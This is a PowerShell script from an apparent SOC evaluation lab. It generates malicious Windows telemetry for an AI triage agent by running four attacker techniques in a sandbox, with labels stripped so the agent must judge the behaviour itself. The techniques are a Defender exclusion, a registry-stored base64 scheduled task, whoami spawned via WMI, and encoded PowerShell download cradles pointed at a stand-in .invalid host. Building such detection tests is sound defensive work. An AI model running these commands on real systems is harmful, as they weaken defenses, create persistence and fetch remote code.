<#
run-atomics.ps1 - malicious half of the agentic-soc-lab eval data.

Runs 4 attacker techniques, each the evil twin of a benign KestrelCare action that trips
the SAME Elastic rule, and writes one ground-truth manifest line per test.

Run inside the Windows Sandbox ONLY, from an elevated PowerShell:
    powershell -ExecutionPolicy Bypass -File C:\lab\atomics\run-atomics.ps1
Show each test's commands without running anything:
    powershell -ExecutionPolicy Bypass -File C:\lab\atomics\run-atomics.ps1 -DetailsOnly

-----------------------------------------------------------------------------------------
WHY THIS WAS REWRITTEN (the "unfair data" / triage-agent-cheats problem)
-----------------------------------------------------------------------------------------
The triage agent was calling activity benign "because it's an Atomic Red Team test": it saw
tell-tale strings like ATOMIC-T1053.005 in task names, registry keys and script-block text.
A real attacker never labels their work, so that data was unfair. The goal of this rewrite:

    the literal string "atomic" (any case) must never appear in anything that lands in the
    Windows event logs WITHIN A TEST'S ALERT TIME WINDOW.

Two findings from the lab's own config drove the design (see sandbox/bootstrap.ps1 and
sandbox/config/winlogbeat.yml):

  1. bootstrap.ps1 turns on PowerShell SCRIPT-BLOCK logging (4104) and MODULE logging for
     *all* modules (4103), and winlogbeat ships the PowerShell/Operational channel to Elastic.
     That means EVERY call to Invoke-AtomicTest emits "atomic" into the alert window no matter
     what -InputArgs you pass, because the Invoke-AtomicRedTeam *module's own source* (function
     names like Invoke-AtomicTestSingle, Merge-InputArgs, ...) is logged to 4104/4103 as it runs.
     You can see this today: datasets/v1 has powershell.file.script_block_text events full of
     that module source.  ===> So NONE of the four tests calls Invoke-AtomicTest any more.
     All four run their underlying commands directly (a real attacker's shape anyway). The
     Invoke-AtomicRedTeam install is dropped entirely: nothing used it, and installing it only
     spewed "atomic" file.path / script-block events.  [Deviates from the original ask that 3
     tests keep using Invoke-AtomicTest with -InputArgs - that is impossible to reconcile with
     the no-"atomic" requirement under this logging config; the ask's own escape clause ("run
     the command directly instead") is applied to all four.]

  2. The launching command line becomes process.parent.command_line on every spawned test
     process, and agent/triage_agent.py both SEARCHES and DISPLAYS that field. So the script's own
     path (C:\lab\atomics\run-atomics.ps1) is itself an "atomic" leak. ===> The script
     re-launches itself from a neutral path (C:\ProgramData\FieldDiag\collector.ps1) and runs
     the tests from there, so every test's parent command line is neutral. (Satisfies "run the
     script from a neutral path".) You can still invoke it from wherever you like.

Residual "atomic" strings (this script's comments, the manifest actor "atomic-red-team", the
real technique IDs) only ever reach 4104 at COMPILE time - i.e. at script start, >10 min
before the first test (see -SetupWaitMinutes) - so they fall in the setup window that the eval
already excludes, exactly as the original design intended. The private manifest file may of
course still contain "atomic" (it is a label file, not telemetry) and is named neutrally on
disk (manifest.jsonl) so its own file-create event carries no "atomic" either.

Payloads are harmless: the two download cradles point at <host>.invalid (RFC 6761 reserved -
never resolves, so nothing is ever downloaded). No cleanup is run; the sandbox is wiped on close.
#>
param(
    [string]$RunId            = ([guid]::NewGuid().ToString()),
    [int]   $SetupWaitMinutes = 12,          # >=10 so setup events fall outside each test's +/-5 min alert window
    [int]   $GapMinutes       = 7,           # >5 so no test's events fall inside another test's +/-5 min context window
    [switch]$DetailsOnly,                     # print each test's commands, run nothing
    [switch]$Relaunched                       # internal: set when we are already running from the neutral path
)

$ErrorActionPreference = 'Continue'
$PsExe      = "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe"
$NeutralDir = 'C:\ProgramData\FieldDiag'                     # neutral working dir (no "atomic")
$NeutralPs  = Join-Path $NeutralDir 'collector.ps1'          # neutral name we actually run from

# ---------- Self-relaunch from a neutral path (fixes the process.parent.command_line leak) ----------
# The ORIGINAL launch (…\atomics\run-atomics.ps1) only lives in the setup window; the relaunched
# copy is the long-lived parent of every test process, so their parent command line is neutral.
if (-not $DetailsOnly -and -not $Relaunched -and $PSCommandPath -ne $NeutralPs) {
    New-Item -ItemType Directory -Path $NeutralDir -Force | Out-Null
    Copy-Item -LiteralPath $PSCommandPath -Destination $NeutralPs -Force
    $relArgs = @('-NoProfile','-ExecutionPolicy','Bypass','-File',$NeutralPs,
                 '-RunId',$RunId,'-SetupWaitMinutes',$SetupWaitMinutes,'-GapMinutes',$GapMinutes,'-Relaunched')
    & $PsExe @relArgs
    return
}

# ---------- Paths / ground-truth manifest (kept exactly as before, only the on-disk name is neutral) ----------
$OutDir   = 'C:\ProgramData\LabRuns'
$Manifest = Join-Path $OutDir 'manifest.jsonl'               # was atomic-manifest.jsonl: the file-create event
                                                             # carried "atomic" in file.path. Content is unchanged.
$RunsDir  = 'C:\runs'
New-Item -ItemType Directory -Path $OutDir -Force | Out-Null

function Write-Manifest {
    param([string]$Action,[string]$Technique,[string]$Guid,[string]$PairedWith,[string]$Verdict,[string]$Detail)
    $line = [ordered]@{
        run_id           = $RunId
        ts_utc           = (Get-Date).ToUniversalTime().ToString('o')
        host             = $env:COMPUTERNAME
        actor            = 'atomic-red-team'                 # private label file: "atomic" is allowed here
        identity         = [Security.Principal.WindowsIdentity]::GetCurrent().Name
        action           = $Action
        technique        = $Technique
        atomic_guid      = $Guid
        paired_with      = $PairedWith
        expected_verdict = $Verdict
        detail           = $Detail
    } | ConvertTo-Json -Compress
    [System.IO.File]::AppendAllText($Manifest, $line + "`n", (New-Object System.Text.UTF8Encoding($false)))
}

# Each technique runs as its OWN new process: detection rules match a new process's command line,
# not cmdlets run inside an already-running PowerShell (same approach as the benign twin).
function Invoke-Child {
    param([string]$FilePath,[string[]]$ArgList)
    Start-Process -FilePath $FilePath -ArgumentList $ArgList -Wait -WindowStyle Hidden
}

function Copy-Manifest {
    if (-not (Test-Path $Manifest)) { return }
    if (Test-Path $RunsDir) {
        $out = Join-Path $RunsDir ("manifest-{0}-{1}.jsonl" -f $env:COMPUTERNAME, $RunId)   # same neutral pattern as KestrelCare
        Copy-Item -Path $Manifest -Destination $out -Force
        Write-Host "Manifest: $out"
    } else {
        Write-Host "$RunsDir is missing. Manifest left at $Manifest"
    }
}

# ---------- Masquerading names + harmless payloads (no literal "atomic" anywhere) ----------
$C2         = 'cdn-assets-07.invalid'                         # RFC 6761 .invalid TLD -> never resolves, nothing downloads
$CradleTask = "IEX (New-Object Net.WebClient).DownloadString('https://$C2/js/app.min.js')"      # T1053.005 payload
$CradleEnc  = "IEX (New-Object Net.WebClient).DownloadString('https://$C2/js/vendor.min.js')"    # T1059.001 payload
$B64Task    = [Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes($CradleTask))   # registry value, decoded by ASCII in the task
$B64Enc     = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($CradleEnc))  # powershell -e wants a UTF-16LE base64 blob

# T1053.005: neutral registry key + neutral task name "SvcHealthCheck" in place of the hardcoded
# ATOMIC-T1053.005 (which also showed up verbatim in HKLM\...\TaskCache\Tree\<taskname> and in
# C:\Windows\System32\Tasks\<taskname>). The task action reads the base64 from the registry and
# IEX-runs it daily - the technique is identical, just unlabelled.
$RegKey   = 'HKCU\Software\Microsoft\Windows\CurrentVersion\HealthSvc'
$RegKeyPs = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\HealthSvc'
$RegVal   = 'Data'
$TaskName = 'SvcHealthCheck'
$TaskRun  = "powershell.exe -windowstyle hidden -c IEX([System.Text.Encoding]::ASCII.GetString([System.Convert]::FromBase64String((Get-ItemProperty -Path '$RegKeyPs').$RegVal)))"

# T1033 SocGholish whoami: identical to the atomic's command, but written with single quotes only
# so it survives being passed as a single -Command argument. Output goes to a random rad*.tmp in %TEMP%.
$SocGholish = @'
$TokenSet=@{U=[Char[]]'ABCDEFGHIJKLMNOPQRSTUVWXYZ';N=[Char[]]'0123456789'};$Upper=Get-Random -Count 5 -InputObject $TokenSet.U;$Number=Get-Random -Count 5 -InputObject $TokenSet.N;$StringSet=$Upper+$Number;$rad=(Get-Random -Count 5 -InputObject $StringSet) -join '';$file='rad'+$rad+'.tmp';whoami.exe /all >> $env:temp\$file
'@

# ---------- The 4 tests: each is the malicious twin of a KestrelCare action tripping the same rule ----------
$tests = @(
    @{ T='T1685';     Guid='0b19f4ee-de90-4059-88cb-63c800c683ed'; Pair='A1 defender_exclusion';
       Detail='Defender folder exclusion on user-writable C:\Users\Public\Downloads via powershell.exe';
       # Run Add-MpPreference in a NEW powershell.exe (the rule "Windows Defender Exclusions Added via
       # PowerShell" matches the process command line); the user-writable staging folder is the tell.
       Run = { Invoke-Child $PsExe @('-NoProfile','-Command',"Add-MpPreference -ExclusionPath 'C:\Users\Public\Downloads'") } },

    @{ T='T1053.005'; Guid='e895677d-4f06-49ab-91b6-ae3742d0a2ba'; Pair='A2 scheduled_task_create';
       Detail='Scheduled task SvcHealthCheck decodes Base64 PowerShell from HKCU and IEX-runs it daily (payload: download cradle to .invalid)';
       # reg add (stores the base64 cradle), then schtasks /Create launched through a FRESH cmd.exe.
       # The rule "Local Scheduled Task Creation" is a SEQUENCE: a shell process (cmd/powershell/...) must
       # START within 1 min before schtasks /Create, correlated by the schtasks parent. Calling schtasks
       # from the long-lived run script failed that sequence; cmd.exe /c schtasks gives the needed fresh
       # parent shell (also the shape most real tooling uses). Both replace the hardcoded ATOMIC names.
       Run = {
           Invoke-Child "$env:SystemRoot\System32\reg.exe" @('add',$RegKey,'/v',$RegVal,'/t','REG_SZ','/d',$B64Task,'/f')
           # Drop a one-line .cmd that creates the task, then run it through a fresh cmd.exe. Doing it this
           # way (rather than passing the quote-heavy /TR straight through Start-Process, which PowerShell
           # 5.1 re-quotes unreliably) guarantees schtasks's parent is a cmd.exe that started <1 min before
           # it - the sequence the rule needs. The .cmd lives in the neutral dir and contains no "atomic".
           $cmdFile = Join-Path $NeutralDir 'reg_task.cmd'
           Set-Content -LiteralPath $cmdFile -Encoding ASCII -Value ('schtasks.exe /Create /F /TN "{0}" /TR "{1}" /sc daily /st 07:45' -f $TaskName, $TaskRun)
           Invoke-Child "$env:SystemRoot\System32\cmd.exe" @('/c',$cmdFile)
       } },

    @{ T='T1033';     Guid='3d257a03-eb80-41c5-b744-bb37ac7f65c7'; Pair='A3 asset_inventory';
       Detail='whoami /all spawned via WMI (Win32_Process.Create) so the parent is WmiPrvSE.exe (fileless recon)';
       # The rule "Whoami Process Activity" only fires for whoami under SYSTEM or a suspicious parent
       # (wmiprvse.exe, wsmprovhost.exe, w3wp.exe, rundll32.exe, regsvr32.exe). whoami from a normal-user
       # powershell parent is ignored. Spawning via WMI makes WmiPrvSE.exe the parent (a real fileless
       # execution shape), which the rule catches. The benign twin runs whoami as SYSTEM, a different path.
       Run = {
           # Spawn whoami.exe DIRECTLY via WMI so its immediate parent is WmiPrvSE.exe. Wrapping it in
           # cmd.exe would make cmd the parent and miss the rule, so there is no shell and no redirect
           # (the output file is a SocGholish nicety, not needed to trip the rule).
           Invoke-Child $PsExe @('-NoProfile','-Command','Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine=\"whoami.exe /all\"} | Out-Null; Start-Sleep -Seconds 3')
       } },

    @{ T='T1059.001'; Guid='a538de64-1c74-46ed-aa60-b995ed302598'; Pair='A4 config_push_encoded';
       Detail='powershell.exe -e with obfuscated IEX (payload: download cradle to .invalid)';
       # cmd.exe -> powershell.exe -e <b64>  : short -e under a cmd.exe parent is what the rule
       # "Suspicious Windows Powershell Arguments" catches (and matches the benign A4 shape). The
       # decoded command is a download cradle, replacing the atomic's "Hello, from PowerShell!".
       Run = { Invoke-Child "$env:SystemRoot\System32\cmd.exe" @('/c','powershell.exe','-NoProfile','-NonInteractive','-e',$B64Enc) } }
)

# ---------- -DetailsOnly: print what each test will run, then stop (no telemetry, no relaunch) ----------
if ($DetailsOnly) {
    foreach ($t in $tests) {
        Write-Host "`n==================== $($t.T) $($t.Guid)  ($($t.Pair))"
        Write-Host "detail : $($t.Detail)"
        Write-Host "command: $($t.Run.ToString().Trim())"
    }
    Write-Host "`nPayload (T1053.005, stored base64)      : $CradleTask"
    Write-Host   "Payload (T1059.001, powershell -e)      : $CradleEnc"
    Write-Host "`nDetails only: no tests were run."
    return
}

# ---------- Setup: one lab_setup marker, then wait so setup events leave every test window ----------
# The first Write-Manifest call happens HERE, in the setup window, which pins the function's
# "atomic-red-team" literal to the setup-window 4104 event rather than to a test window.
if (-not (([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(
          [Security.Principal.WindowsBuiltInRole]::Administrator))) {
    Write-Host "WARNING: not elevated - Add-MpPreference and schtasks /Create will fail. Run from an elevated PowerShell."
}
Write-Manifest 'setup' '' '' '' 'lab_setup' "Running from $NeutralPs; waiting $SetupWaitMinutes min before first test"
Write-Host "Setup done. Waiting $SetupWaitMinutes min so setup events fall outside each test's alert window..."
Start-Sleep -Seconds ($SetupWaitMinutes * 60)

# ---------- Run the tests ----------
# dataset_builder/export_dataset.py pulls +/-5 min of host logs around each alert's original event time.
# Tests closer than 5 min apart would put one test's events inside another test's context.
for ($i = 0; $i -lt $tests.Count; $i++) {
    $t = $tests[$i]
    Write-Host "== $(Get-Date -Format HH:mm:ss) $($t.T) $($t.Guid)  ($($t.Pair))"
    & $t.Run
    Write-Manifest 'atomic_test' $t.T $t.Guid $t.Pair 'malicious' $t.Detail
    if ($i -lt $tests.Count - 1) {
        Write-Host "   waiting $GapMinutes min before the next test..."
        Start-Sleep -Seconds ($GapMinutes * 60)
    }
}

Copy-Manifest
Write-Host "Tests done."
